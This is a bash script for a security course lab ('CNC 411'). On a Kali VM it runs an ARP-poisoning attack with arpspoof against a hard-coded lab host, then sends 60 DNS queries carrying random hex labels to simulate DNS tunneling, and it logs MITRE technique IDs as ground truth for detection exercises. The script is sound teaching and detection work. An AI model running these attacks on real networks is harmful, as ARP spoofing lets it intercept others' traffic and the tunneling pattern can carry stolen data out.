#!/usr/bin/env bash
# CNC 411 lab - the network attack story. Run on the Kali VM only.
# Usage: bash network.sh 11     records RUN-2026-011 and 012
#   1. ARP poisoning    T1557.002  Kali tells linux01 that it is DC01, for 20 seconds
#   2. DNS tunneling    T1071.004  random text hidden in 60 DNS names, sent to DC01
# The names end in .test, which does not exist on the internet. No real data is sent.
set -euo pipefail

VICTIM="192.168.88.20"      # hard-coded: linux01
SERVER="192.168.88.10"      # hard-coded: DC01
FIRST="${1:?Give the first run number, for example 11}"
[[ "$FIRST" =~ ^[0-9]{1,3}$ ]] || { echo "The run number must be a number, like 11." >&2; exit 1; }
FIRST=$((10#$FIRST))

ROUTE="$(ip -4 route get "$VICTIM")"
if [[ "$ROUTE" == *" via "* ]]; then echo "linux01 is not on the local lab network. Stopping." >&2; exit 1; fi
CARD="$(sed -n 's/.* dev \([^ ]*\).*/\1/p' <<< "$ROUTE")"
SOURCE_IP="$(sed -n 's/.* src \([0-9.]*\).*/\1/p' <<< "$ROUTE")"

OUT="$HOME/lab-runs"
mkdir -p "$OUT"
TRUTH="$OUT/ground_truth.csv"
[[ -f "$TRUTH" ]] || echo "exercise_run_id,mitre_technique_id,source_ip,target,start_utc,end_utc" > "$TRUTH"
now() { date -u +%Y-%m-%dT%H:%M:%SZ; }
record() {   # number, technique, target, start
    local run end
    run="$(printf 'RUN-2026-%03d' "$1")"; end="$(now)"
    echo "$run,$2,$SOURCE_IP,$3,$4,$end" >> "$TRUTH"
    echo "[$run] $2 done, $4 to $end"
}

echo "sudo is needed to send forged ARP packets."
sudo -v

echo "== 1. Pretending to be DC01 for 20 seconds"
START="$(now)"
# Ctrl+C (INT) at the end makes arpspoof repair the address again.
sudo timeout -s INT 20 arpspoof -i "$CARD" -t "$VICTIM" "$SERVER" 2>&1 | tail -3 || true
record "$FIRST" T1557.002 "$VICTIM" "$START"
sleep 5

echo "== 2. Hiding data in DNS names"
START="$(now)"
python3 - "$SERVER" <<'PY'
import os, socket, struct, sys, time
link = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
for number in range(60):
    labels = [f"{number:03d}{os.urandom(16).hex()}", "t", "tunnel", "test"]
    name = b"".join(bytes([len(x)]) + x.encode() for x in labels) + b"\0"
    link.sendto(struct.pack(">HHHHHH", number + 1, 0x0100, 1, 0, 0, 0) + name + struct.pack(">HH", 16, 1),
                (sys.argv[1], 53))
    time.sleep(0.25)
print("60 queries sent")
PY
record $((FIRST + 1)) T1071.004 "$SERVER" "$START"
echo "Finished. Ground truth saved in $TRUTH"
